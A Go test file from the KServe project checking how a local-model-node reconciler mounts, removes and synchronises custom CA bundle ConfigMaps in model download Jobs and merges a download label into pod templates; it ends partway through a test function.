//go:build distro

/*
Copyright 2024 The KServe Authors.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package localmodelnode

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"testing"
	"time"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/labels"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/types"
	"k8s.io/client-go/kubernetes"
	"k8s.io/client-go/rest"
	"k8s.io/utils/ptr"
	ctrl "sigs.k8s.io/controller-runtime"
	"sigs.k8s.io/controller-runtime/pkg/client"
	"sigs.k8s.io/controller-runtime/pkg/client/fake"

	"github.com/kserve/kserve/pkg/apis/serving/v1alpha1"
	"github.com/kserve/kserve/pkg/constants"
	"github.com/kserve/kserve/pkg/controller/v1alpha1/localmodel/jobs"
	controllerutils "github.com/kserve/kserve/pkg/controller/v1alpha1/utils"
	"github.com/kserve/kserve/pkg/credentials/s3"
	pkgtypes "github.com/kserve/kserve/pkg/types"
)

func TestMountODHCustomCABundle(t *testing.T) {
	oldConfig := storageInitializerConfig
	t.Cleanup(func() { storageInitializerConfig = oldConfig })

	const namespace = "ca-test-namespace"
	const sourceNamespace = "applications-ca-test"
	const configuredPath = "/configured/custom-certs"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	tests := []struct {
		name          string
		bundleData    map[string]string
		env           []corev1.EnvVar
		extraVolume   *corev1.Volume
		wantMounted   bool
		wantMountPath string
	}{
		{name: "bundle present", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, wantMounted: true, wantMountPath: configuredPath},
		{name: "bundle absent"},
		{name: "bundle empty", bundleData: map[string]string{constants.DefaultCaBundleFileName: "  \n"}},
		{name: "wrong file key", bundleData: map[string]string{"odh-ca-bundle.crt": "test certificate"}},
		{name: "explicit CA ConfigMap", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: "explicit-bundle"}}},
		{name: "explicit AWS CA", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: s3.AWSCABundleConfigMap, Value: "explicit-bundle"}}},
		{name: "explicit SSL certificate file", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: "SSL_CERT_FILE", Value: "/explicit/ca.pem"}}},
		{name: "CA from ValueFrom", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: "SSL_CERT_FILE", ValueFrom: &corev1.EnvVarSource{FieldRef: &corev1.ObjectFieldSelector{FieldPath: "metadata.name"}}}}},
		{name: "empty SSL certificate file", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: "SSL_CERT_FILE"}}, wantMounted: true, wantMountPath: configuredPath},
		{name: "CA mount path from ValueFrom", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: constants.CaBundleVolumeMountPathEnvVarKey, ValueFrom: &corev1.EnvVarSource{FieldRef: &corev1.ObjectFieldSelector{FieldPath: "metadata.name"}}}}},
		{name: "empty CA ConfigMap name", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: constants.CaBundleConfigMapNameEnvVarKey}}, wantMounted: true, wantMountPath: configuredPath},
		{name: "existing mount path", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: "/existing/custom-certs"}}, wantMounted: true, wantMountPath: "/existing/custom-certs"},
		{name: "empty mount path", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, env: []corev1.EnvVar{{Name: constants.CaBundleVolumeMountPathEnvVarKey}}, wantMounted: true, wantMountPath: configuredPath},
		{name: "volume name collision", bundleData: map[string]string{constants.DefaultCaBundleFileName: "test certificate"}, extraVolume: &corev1.Volume{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}}},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			storageInitializerConfig = &pkgtypes.StorageInitializerConfig{CaBundleVolumeMountPath: configuredPath}
			scheme := runtime.NewScheme()
			if err := corev1.AddToScheme(scheme); err != nil {
				t.Fatal(err)
			}
			var objects []client.Object
			if tt.bundleData != nil {
				objects = append(objects, &corev1.ConfigMap{
					ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: sourceNamespace},
					Data:       tt.bundleData,
				})
				if strings.TrimSpace(tt.bundleData[constants.DefaultCaBundleFileName]) != "" {
					objects = append(objects, &corev1.ConfigMap{
						ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: namespace},
						Data:       tt.bundleData,
					})
				}
			}
			reader := fake.NewClientBuilder().WithScheme(scheme).WithObjects(objects...).Build()
			reconciler := &LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}
			job := &batchv1.Job{
				ObjectMeta: metav1.ObjectMeta{Namespace: namespace},
				Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
					Containers: []corev1.Container{{
						Name: "download", Env: append([]corev1.EnvVar(nil), tt.env...),
						VolumeMounts: []corev1.VolumeMount{{Name: constants.PvcSourceMountName, MountPath: MountPath}},
					}},
					Volumes: []corev1.Volume{{Name: constants.PvcSourceMountName}},
				}}},
			}
			if tt.extraVolume != nil {
				job.Spec.Template.Spec.Volumes = append(job.Spec.Template.Spec.Volumes, *tt.extraVolume)
			}
			before := job.DeepCopy()
			if err := reconciler.mountODHCustomCABundle(context.Background(), job); err != nil {
				t.Fatal(err)
			}
			if !tt.wantMounted {
				if !reflect.DeepEqual(job, before) {
					t.Fatalf("job changed without a usable implicit CA bundle: %#v", job.Spec.Template.Spec)
				}
				return
			}

			pod := job.Spec.Template.Spec
			if len(pod.Volumes) != len(before.Spec.Template.Spec.Volumes)+1 || len(pod.Containers[0].VolumeMounts) != 2 {
				t.Fatalf("expected one CA volume and mount in addition to PVC: %#v", pod)
			}
			volume := pod.Volumes[len(pod.Volumes)-1]
			if volume.Name != CaBundleVolumeName || volume.ConfigMap == nil || volume.ConfigMap.Name != odhCustomCABundleConfigMapName || volume.ConfigMap.Optional == nil || !*volume.ConfigMap.Optional {
				t.Fatalf("unexpected CA ConfigMap volume: %#v", volume)
			}
			mount := pod.Containers[0].VolumeMounts[1]
			if mount.Name != CaBundleVolumeName || mount.MountPath != tt.wantMountPath || !mount.ReadOnly {
				t.Fatalf("unexpected CA mount: %#v", mount)
			}
			envValues := map[string]string{}
			envCounts := map[string]int{}
			for _, env := range pod.Containers[0].Env {
				envValues[env.Name] = env.Value
				envCounts[env.Name]++
			}
			if envValues[constants.CaBundleConfigMapNameEnvVarKey] != odhCustomCABundleConfigMapName ||
				envValues[constants.CaBundleVolumeMountPathEnvVarKey] != tt.wantMountPath ||
				envCounts[constants.CaBundleConfigMapNameEnvVarKey] != 1 ||
				envCounts[constants.CaBundleVolumeMountPathEnvVarKey] != 1 {
				t.Fatalf("unexpected CA environment: %#v", pod.Containers[0].Env)
			}
			once := job.DeepCopy()
			if err := reconciler.mountODHCustomCABundle(context.Background(), job); err != nil || !reflect.DeepEqual(job, once) {
				t.Fatalf("repeated CA injection changed job or failed: %v", err)
			}
		})
	}
}

func TestMountODHCustomCABundleWaitsForNamespaceCopy(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	for _, tt := range []struct {
		name       string
		sourceData *string
		targetData *string
		explicit   bool
		managed    bool
		wantErr    bool
		wantMount  bool
	}{
		{name: "matching copy", sourceData: ptr.To("certificate"), targetData: ptr.To("certificate"), wantMount: true},
		{name: "copy missing", sourceData: ptr.To("certificate"), wantErr: true},
		{name: "copy stale", sourceData: ptr.To("new certificate"), targetData: ptr.To("old certificate"), wantErr: true},
		{name: "leftover copy", targetData: ptr.To("old certificate"), wantErr: true},
		{name: "source empty with copy", sourceData: ptr.To("  "), targetData: ptr.To("old certificate"), wantErr: true},
		{name: "system trust", wantMount: false},
		{name: "explicit CA does not wait", sourceData: ptr.To("certificate"), explicit: true},
		{name: "managed OCI CA waits", sourceData: ptr.To("certificate"), managed: true, wantErr: true},
		{name: "managed OCI CA mounts matching copy", sourceData: ptr.To("certificate"), targetData: ptr.To("certificate"), managed: true, wantMount: true},
	} {
		t.Run(tt.name, func(t *testing.T) {
			scheme := runtime.NewScheme()
			if err := corev1.AddToScheme(scheme); err != nil {
				t.Fatal(err)
			}
			var objects []client.Object
			if tt.sourceData != nil {
				objects = append(objects, &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: sourceNamespace}, Data: map[string]string{constants.DefaultCaBundleFileName: *tt.sourceData}})
			}
			if tt.targetData != nil {
				objects = append(objects, &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: jobNamespace}, Data: map[string]string{constants.DefaultCaBundleFileName: *tt.targetData}})
			}
			reader := fake.NewClientBuilder().WithScheme(scheme).WithObjects(objects...).Build()
			job := &batchv1.Job{ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace}, Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{Containers: []corev1.Container{{Name: "download"}}}}}}
			if tt.explicit {
				job.Spec.Template.Spec.Containers[0].Env = []corev1.EnvVar{{Name: "SSL_CERT_FILE", Value: "/explicit/ca.pem"}}
			}
			if tt.managed {
				job.Spec.Template.Spec.Containers[0].Env = []corev1.EnvVar{
					{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
					{Name: s3.AWSCABundle, Value: "/etc/ssl/custom-certs/cabundle.crt"},
				}
			}
			before := job.DeepCopy()
			err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job)
			if (err != nil) != tt.wantErr {
				t.Fatalf("expected error=%t, got %v", tt.wantErr, err)
			}
			if !tt.wantMount && !reflect.DeepEqual(job, before) {
				t.Fatalf("Job changed without a synchronized implicit bundle: %#v", job.Spec.Template.Spec)
			}
			if tt.wantMount && len(job.Spec.Template.Spec.Volumes) != 1 {
				t.Fatalf("expected the namespace-local CA volume, got %#v", job.Spec.Template.Spec.Volumes)
			}
		})
	}
}

func TestMountODHCustomCABundleRemovesImplicitS3DefaultsWithoutSource(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	scheme := runtime.NewScheme()
	if err := corev1.AddToScheme(scheme); err != nil {
		t.Fatal(err)
	}
	reader := fake.NewClientBuilder().WithScheme(scheme).Build()
	job := &batchv1.Job{
		ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace},
		Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
			Containers: []corev1.Container{{Name: "download", Env: []corev1.EnvVar{
				{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
				{Name: s3.AWSCABundle, Value: implicitODHS3CABundlePath},
				{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
				{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: constants.DefaultCaBundleVolumeMountPath},
			}, VolumeMounts: []corev1.VolumeMount{{Name: CaBundleVolumeName, MountPath: constants.DefaultCaBundleVolumeMountPath, ReadOnly: true}}}},
			Volumes: []corev1.Volume{{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{
				LocalObjectReference: corev1.LocalObjectReference{Name: odhCustomCABundleConfigMapName},
			}}}},
		}}},
	}
	if err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job); err != nil {
		t.Fatal(err)
	}
	container := job.Spec.Template.Spec.Containers[0]
	if len(job.Spec.Template.Spec.Volumes) != 0 || len(container.VolumeMounts) != 0 {
		t.Fatalf("implicit CA volume was not removed: volumes=%#v mounts=%#v", job.Spec.Template.Spec.Volumes, container.VolumeMounts)
	}
	for _, env := range container.Env {
		if env.Name == s3.AWSCABundleConfigMap || env.Name == s3.AWSCABundle ||
			env.Name == constants.CaBundleConfigMapNameEnvVarKey || env.Name == constants.CaBundleVolumeMountPathEnvVarKey {
			t.Fatalf("implicit CA environment was not removed: %#v", container.Env)
		}
	}
}

func TestMountODHCustomCABundleRemovesManagedWiringWithCallerSettings(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)

	for _, tt := range []struct {
		name              string
		env               []corev1.EnvVar
		wantConfigMapName string
		wantMountPathFrom bool
	}{
		{
			name: "preserve mount path ValueFrom",
			env: []corev1.EnvVar{
				{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
				{Name: s3.AWSCABundle, Value: implicitODHS3CABundlePath},
				{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
				{Name: constants.CaBundleVolumeMountPathEnvVarKey, ValueFrom: &corev1.EnvVarSource{
					FieldRef: &corev1.ObjectFieldSelector{FieldPath: "metadata.name"},
				}},
			},
			wantMountPathFrom: true,
		},
		{
			name: "preserve alternate config map",
			env: []corev1.EnvVar{
				{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
				{Name: s3.AWSCABundle, Value: implicitODHS3CABundlePath},
				{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: "caller-bundle"},
				{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: constants.DefaultCaBundleVolumeMountPath},
			},
			wantConfigMapName: "caller-bundle",
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			scheme := runtime.NewScheme()
			if err := corev1.AddToScheme(scheme); err != nil {
				t.Fatal(err)
			}
			reader := fake.NewClientBuilder().WithScheme(scheme).Build()
			job := &batchv1.Job{
				ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace},
				Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
					Containers: []corev1.Container{{
						Name: "download", Env: tt.env,
						VolumeMounts: []corev1.VolumeMount{{Name: CaBundleVolumeName, MountPath: constants.DefaultCaBundleVolumeMountPath, ReadOnly: true}},
					}},
					Volumes: []corev1.Volume{{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{
						LocalObjectReference: corev1.LocalObjectReference{Name: odhCustomCABundleConfigMapName},
					}}}},
				}}},
			}

			if err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job); err != nil {
				t.Fatal(err)
			}
			if len(job.Spec.Template.Spec.Volumes) != 0 || len(job.Spec.Template.Spec.Containers[0].VolumeMounts) != 0 {
				t.Fatalf("managed CA volume was not removed: volumes=%#v mounts=%#v", job.Spec.Template.Spec.Volumes, job.Spec.Template.Spec.Containers[0].VolumeMounts)
			}

			var foundConfigMapName, foundMountPathFrom bool
			for _, env := range job.Spec.Template.Spec.Containers[0].Env {
				switch env.Name {
				case s3.AWSCABundleConfigMap, s3.AWSCABundle, constants.CaBundleConfigMapNameEnvVarKey:
					if env.Value == odhCustomCABundleConfigMapName || env.Name == s3.AWSCABundle {
						t.Fatalf("managed CA environment was not removed: %#v", job.Spec.Template.Spec.Containers[0].Env)
					}
					if env.Name == constants.CaBundleConfigMapNameEnvVarKey && env.Value == tt.wantConfigMapName {
						foundConfigMapName = true
					}
				case constants.CaBundleVolumeMountPathEnvVarKey:
					foundMountPathFrom = env.ValueFrom != nil
				}
			}
			if tt.wantConfigMapName != "" && !foundConfigMapName {
				t.Fatalf("caller config map setting was not preserved: %#v", job.Spec.Template.Spec.Containers[0].Env)
			}
			if tt.wantMountPathFrom && !foundMountPathFrom {
				t.Fatalf("caller ValueFrom mount path was not preserved: %#v", job.Spec.Template.Spec.Containers[0].Env)
			}
		})
	}
}

func TestMountODHCustomCABundleRemovesManagedWiringButPreservesExplicitCA(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	for _, tt := range []struct {
		name        string
		explicitEnv corev1.EnvVar
		wantValue   string
	}{
		{name: "SSL_CERT_FILE", explicitEnv: corev1.EnvVar{Name: "SSL_CERT_FILE", Value: "/explicit/ca.pem"}, wantValue: "/explicit/ca.pem"},
		{name: "REQUESTS_CA_BUNDLE", explicitEnv: corev1.EnvVar{Name: "REQUESTS_CA_BUNDLE", Value: "/explicit/ca.pem"}, wantValue: "/explicit/ca.pem"},
		{name: "AWS_CA_BUNDLE", explicitEnv: corev1.EnvVar{Name: s3.AWSCABundle, Value: "/explicit/ca.pem"}, wantValue: "/explicit/ca.pem"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			scheme := runtime.NewScheme()
			if err := corev1.AddToScheme(scheme); err != nil {
				t.Fatal(err)
			}
			reader := fake.NewClientBuilder().WithScheme(scheme).Build()
			job := &batchv1.Job{
				ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace},
				Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
					Containers: []corev1.Container{{Name: "download", Env: []corev1.EnvVar{
						tt.explicitEnv,
						{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
						{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
						{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: constants.DefaultCaBundleVolumeMountPath},
					}, VolumeMounts: []corev1.VolumeMount{{Name: CaBundleVolumeName, MountPath: constants.DefaultCaBundleVolumeMountPath, ReadOnly: true}}}},
					Volumes: []corev1.Volume{{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{
						LocalObjectReference: corev1.LocalObjectReference{Name: odhCustomCABundleConfigMapName},
					}}}},
				}}},
			}
			if err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job); err != nil {
				t.Fatal(err)
			}
			container := job.Spec.Template.Spec.Containers[0]
			if len(job.Spec.Template.Spec.Volumes) != 0 || len(container.VolumeMounts) != 0 {
				t.Fatalf("managed CA volume was not removed: volumes=%#v mounts=%#v", job.Spec.Template.Spec.Volumes, container.VolumeMounts)
			}
			for _, env := range container.Env {
				if env.Name == tt.explicitEnv.Name {
					if env.Value != tt.wantValue {
						t.Fatalf("explicit CA env changed: %#v", container.Env)
					}
					continue
				}
				if env.Name == s3.AWSCABundleConfigMap || env.Name == constants.CaBundleConfigMapNameEnvVarKey || env.Name == constants.CaBundleVolumeMountPathEnvVarKey {
					t.Fatalf("managed CA env was not removed: %#v", container.Env)
				}
			}
		})
	}
}

func TestMountODHCustomCABundleWaitsForSourceWithExplicitCA(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	scheme := runtime.NewScheme()
	if err := corev1.AddToScheme(scheme); err != nil {
		t.Fatal(err)
	}
	source := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: sourceNamespace}, Data: map[string]string{constants.DefaultCaBundleFileName: "certificate"}}
	reader := fake.NewClientBuilder().WithScheme(scheme).WithObjects(source).Build()
	job := &batchv1.Job{
		ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace},
		Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
			Containers: []corev1.Container{{Name: "download", Env: []corev1.EnvVar{
				{Name: "SSL_CERT_FILE", Value: "/explicit/ca.pem"},
				{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
				{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
				{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: constants.DefaultCaBundleVolumeMountPath},
			}, VolumeMounts: []corev1.VolumeMount{{Name: CaBundleVolumeName, MountPath: constants.DefaultCaBundleVolumeMountPath, ReadOnly: true}}}},
			Volumes: []corev1.Volume{{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{
				LocalObjectReference: corev1.LocalObjectReference{Name: odhCustomCABundleConfigMapName},
			}}}},
		}}},
	}
	before := job.DeepCopy()
	err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job)
	if err == nil {
		t.Fatal("expected the Job to wait for the namespace-local managed CA copy")
	}
	if !reflect.DeepEqual(job, before) {
		t.Fatalf("Job changed while waiting for managed CA copy: before=%#v after=%#v", before.Spec.Template.Spec, job.Spec.Template.Spec)
	}
}

func TestMountODHCustomCABundleKeepsExplicitAWSPathAndExistingMount(t *testing.T) {
	const sourceNamespace = "applications-ca-test"
	const jobNamespace = "model-serving-cache"
	const explicitPath = "/opt/custom-certs/cabundle.crt"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)
	scheme := runtime.NewScheme()
	if err := corev1.AddToScheme(scheme); err != nil {
		t.Fatal(err)
	}
	bundle := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: sourceNamespace}, Data: map[string]string{constants.DefaultCaBundleFileName: "certificate"}}
	target := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: jobNamespace}, Data: map[string]string{constants.DefaultCaBundleFileName: "certificate"}}
	reader := fake.NewClientBuilder().WithScheme(scheme).WithObjects(bundle, target).Build()
	job := &batchv1.Job{
		ObjectMeta: metav1.ObjectMeta{Namespace: jobNamespace},
		Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
			Containers: []corev1.Container{{Name: "download", Env: []corev1.EnvVar{
				{Name: s3.AWSCABundleConfigMap, Value: odhCustomCABundleConfigMapName},
				{Name: s3.AWSCABundle, Value: explicitPath},
				{Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName},
				{Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: filepath.Dir(explicitPath)},
			}, VolumeMounts: []corev1.VolumeMount{{Name: CaBundleVolumeName, MountPath: filepath.Dir(explicitPath), ReadOnly: true}}}},
			Volumes: []corev1.Volume{{Name: CaBundleVolumeName, VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{
				LocalObjectReference: corev1.LocalObjectReference{Name: odhCustomCABundleConfigMapName},
			}}}},
		}}},
	}
	before := job.DeepCopy()
	if err := (&LocalModelNodeReconciler{APIReader: reader, Log: ctrl.Log.WithName("ca-test")}).mountODHCustomCABundle(context.Background(), job); err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(job, before) {
		t.Fatalf("explicit AWS CA path or existing mount changed: before=%#v after=%#v", before.Spec.Template.Spec, job.Spec.Template.Spec)
	}
}

type failingCABundleReader struct{ client.Reader }

func (f failingCABundleReader) Get(context.Context, client.ObjectKey, client.Object, ...client.GetOption) error {
	return errors.New("ConfigMap read failed")
}

func TestMountODHCustomCABundleReadError(t *testing.T) {
	job := &batchv1.Job{
		ObjectMeta: metav1.ObjectMeta{Namespace: "ca-test-namespace"},
		Spec: batchv1.JobSpec{Template: corev1.PodTemplateSpec{Spec: corev1.PodSpec{
			Containers: []corev1.Container{{Name: "download"}},
		}}},
	}
	reconciler := &LocalModelNodeReconciler{APIReader: failingCABundleReader{}, Log: ctrl.Log.WithName("ca-test")}
	if err := reconciler.mountODHCustomCABundle(context.Background(), job); err == nil {
		t.Fatal("expected ConfigMap read error to stop Job creation and trigger reconcile retry")
	}
}

// newFakeClusterClientset stands in for the reconciler's Clientset field, whose
// concrete *kubernetes.Clientset type cannot be replaced by client-go fakes. It
// serves the namespace carrying the given OpenShift MCS annotation, which
// enhanceDownloadJob resolves through resolveMCSLevel.
func newFakeClusterClientset(t *testing.T, namespace, mcsLevel string) *kubernetes.Clientset {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/api/v1/namespaces/", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(&corev1.Namespace{
			TypeMeta:   metav1.TypeMeta{APIVersion: "v1", Kind: "Namespace"},
			ObjectMeta: metav1.ObjectMeta{Name: namespace, Annotations: map[string]string{"openshift.io/sa.scc.mcs": mcsLevel}},
		})
	})
	server := httptest.NewServer(mux)
	t.Cleanup(server.Close)
	// An explicit content type keeps client-gen's protobuf default from kicking
	// in, so the handler above sees and returns JSON.
	clientset, err := kubernetes.NewForConfig(&rest.Config{
		Host:          server.URL,
		ContentConfig: rest.ContentConfig{ContentType: "application/json"},
	})
	if err != nil {
		t.Fatal(err)
	}
	return clientset
}

// downloadPolicySelector mirrors the podSelector of the static
// kserve-localmodel-download NetworkPolicy in
// config/overlays/odh-modelcache/network-policies.yaml.
func downloadPolicySelector(t *testing.T) labels.Selector {
	t.Helper()
	selector, err := metav1.LabelSelectorAsSelector(&metav1.LabelSelector{
		MatchLabels: map[string]string{constants.DownloadJobLabelKey: constants.DownloadJobLabelValueNode},
	})
	if err != nil {
		t.Fatal(err)
	}
	return selector
}

func TestEnhanceDownloadJob(t *testing.T) {
	const sourceNamespace = "applications-enhance-test"
	const cacheNamespace = "model-serving-cache"
	const storageKey = "0123456789abcdef"
	const sourceModelUri = "s3://mybucket/mymodel"
	t.Setenv(controllerutils.KServeConfigNamespaceEnv, sourceNamespace)

	oldJobNamespace, oldStorageConfig, oldFSGroup := jobNamespace, storageInitializerConfig, FSGroup
	t.Cleanup(func() {
		jobNamespace, storageInitializerConfig, FSGroup = oldJobNamespace, oldStorageConfig, oldFSGroup
	})
	jobNamespace = cacheNamespace
	storageInitializerConfig = nil
	FSGroup = nil
	clientset := newFakeClusterClientset(t, cacheNamespace, "s0:c1,c2")

	newReconciler := func(t *testing.T) *LocalModelNodeReconciler {
		t.Helper()
		scheme := runtime.NewScheme()
		if err := corev1.AddToScheme(scheme); err != nil {
			t.Fatal(err)
		}
		reader := fake.NewClientBuilder().WithScheme(scheme).Build()
		return &LocalModelNodeReconciler{
			APIReader: reader,
			Clientset: clientset,
			Log:       ctrl.Log.WithName("enhance-download-test"),
		}
	}

	// downloadJob mirrors the Job launchJob builds before enhanceDownloadJob runs,
	// trimmed to what the hook needs: a container with args and volume mounts plus
	// caller-set template metadata that must survive the label merge.
	downloadJob := func(templateLabels, templateAnnotations map[string]string) *batchv1.Job {
		return &batchv1.Job{
			ObjectMeta: metav1.ObjectMeta{
				GenerateName: "model-iris-gpu-",
				Namespace:    cacheNamespace,
				Labels:       map[string]string{"model": "iris", "node": "worker-1"},
			},
			Spec: batchv1.JobSpec{
				Template: corev1.PodTemplateSpec{
					ObjectMeta: metav1.ObjectMeta{Labels: templateLabels, Annotations: templateAnnotations},
					Spec: corev1.PodSpec{
						Containers: []corev1.Container{{
							Name: jobs.DownloadContainerName,
							Args: []string{sourceModelUri, MountPath},
							VolumeMounts: []corev1.VolumeMount{{
								Name:      constants.PvcSourceMountName,
								MountPath: MountPath,
								SubPath:   filepath.Join("models", storageKey),
							}},
						}},
					},
				},
			},
		}
	}

	// The literal label maps below are the selector values of the overlay's
	// kserve-localmodel-download NetworkPolicy: asserting them here keeps the Go
	// constants equal to the manifest literals, which kserve-module's render test
	// pins independently (it cannot import this module's constants).
	t.Run("merges the node download label without replacing template metadata", func(t *testing.T) {
		job := downloadJob(
			map[string]string{"model": "iris", "node": "worker-1"},
			map[string]string{"note": "caller-owned"},
		)
		if err := newReconciler(t).enhanceDownloadJob(context.Background(), job, storageKey); err != nil {
			t.Fatal(err)
		}

		wantLabels := map[string]string{
			"model":                                 "iris",
			"node":                                  "worker-1",
			"serving.kserve.io/localmodel-download": "node",
		}
		if !reflect.DeepEqual(job.Spec.Template.Labels, wantLabels) {
			t.Fatalf("pod template labels = %#v, want the download label merged with the caller's", job.Spec.Template.Labels)
		}
		if job.Spec.Template.Annotations["note"] != "caller-owned" {
			t.Fatalf("template annotations were not preserved: %#v", job.Spec.Template.Annotations)
		}
		if len(job.Labels) != 2 || job.Labels["model"] != "iris" || job.Labels["node"] != "worker-1" {
